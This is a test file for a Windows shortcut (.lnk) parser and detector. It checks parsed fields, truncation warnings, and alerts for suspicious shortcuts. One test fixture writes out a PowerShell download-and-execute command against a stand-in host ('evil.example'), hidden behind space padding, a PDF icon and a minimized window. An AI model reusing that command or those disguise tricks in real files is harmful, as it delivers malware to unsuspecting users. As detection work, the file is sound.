import { describe, expect, it } from 'vitest';
import type { Parsed } from '../core/types';
import { windowsShortcut } from '../testing/samples';
import { detect } from './index';
import { inspect } from './inspect';
import lnk from './lnk';

const parse = (data: Uint8Array) => lnk.parse(data, { name: 'x.lnk', names: [] }) as Parsed;
const summary = (r: Parsed, label: string) => r.summary.find(([l]) => l === label)?.[1];

describe('Windows shortcuts', () => {
    it('reads the sample: its target, path, strings, and the machine it was made on', () => {
        const data = windowsShortcut();
        expect(detect(data, 'x.lnk').id).toBe('lnk');
        const r = parse(data);
        expect(r.warnings).toEqual([]);
        expect(r.alerts).toEqual([]);
        expect(summary(r, 'Target')).toBe('C:\\Windows\\System32\\notepad.exe');
        expect(summary(r, 'Arguments')).toBe('readme.txt');
        expect(summary(r, 'In')).toBe('C:\\Windows\\System32');
        expect(summary(r, 'Made on')).toBe('chimera-pc');
        expect(r.fields.find((f) => f.name === 'Target ID list')!.value).toBe('C:\\Windows\\System32\\notepad.exe');
        const tracker = r.fields.find((f) => f.name === 'Extra data')!.children![0];
        expect(tracker.value).toBe('machine “chimera-pc”, network card 00:11:22:33:44:55');
        expect(r.end).toBe(data.length);
    });

    it('calls out a shortcut that runs a script host with a command, from a web address, under a document’s icon, out of sight', () => {
        const r = parse(
            windowsShortcut({
                path: 'C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe',
                args: `${' '.repeat(250)}-w hidden -c "iwr https://evil.example/a.ps1 | iex"`,
                icon: 'C:\\Users\\Public\\invoice.pdf',
                show: 7,
            })
        );
        expect(r.alerts).toHaveLength(5);
        // The padding shown as a count, so the command it hides is in view here.
        expect(r.alerts![0]).toBe('It runs powershell.exe with arguments: “[250 spaces] -w hidden -c "iwr https://evil.example/a.ps1 | iex"”.');
        expect(summary(r, 'Arguments')).toBe('[250 spaces] -w hidden -c "iwr https://evil.example/a.ps1 | iex"');
        expect(r.alerts![1]).toMatch(/^Its arguments are padded or long \(301 characters\): Windows’ Properties dialog shows only the first 260/);
        expect(r.alerts![2]).toBe('Its arguments reach out to https://evil.example/a.ps1.');
        expect(r.alerts![3]).toBe('It wears a document’s icon (C:\\Users\\Public\\invoice.pdf) while it runs powershell.exe.');
        expect(r.alerts![4]).toBe('Its window opens minimized, without focus: what it runs stays out of view.');
    });

    it('calls out a payload appended after the end', async () => {
        const data = new Uint8Array([...windowsShortcut(), ...new TextEncoder().encode('MZ appended payload')]);
        const r = await inspect(data, { name: 'x.lnk', names: [] });
        expect(r.format.id).toBe('lnk');
        expect(r.checks.some((c) => c.level === 'danger' && /after the end/.test(c.text))).toBe(true);
    });

    it('says when it’s cut short, its ID list doesn’t end or runs over, or reserved bytes are set; refuses what isn’t one', () => {
        const data = windowsShortcut();
        expect(parse(data.subarray(0, data.length - 4)).warnings).toEqual(['The extra data has no block of 0 to end it: the file has been cut short.']);
        expect(parse(data.subarray(0, 300)).warnings[0]).toMatch(/runs past the end of the file: it has been cut short\.$/);
        const reserved = data.slice();
        reserved[70] = 1;
        expect(parse(reserved).warnings).toEqual(['The header’s reserved bytes (66 to 75) aren’t zero, as the specification has them.']);
        // The last shell item made one byte longer, over the list's end marker.
        const over = data.slice();
        const listEnd = 76 + 2 + (over[76] | (over[77] << 8));
        const last = over.subarray(78, listEnd - 2);
        let p = 0;
        while (p + (last[p] | (last[p + 1] << 8)) < last.length) p += last[p] | (last[p + 1] << 8);
        over[78 + p] += 4;
        expect(parse(over).warnings[0]).toMatch(/^A shell item in the target’s ID list \(at \d+\) runs past the list\.$/);
        expect(() => parse(new TextEncoder().encode('not a shortcut, just some text that is long enough to be one').subarray(0, 60))).toThrow(/^This isn’t a Windows shortcut/);
    });
});
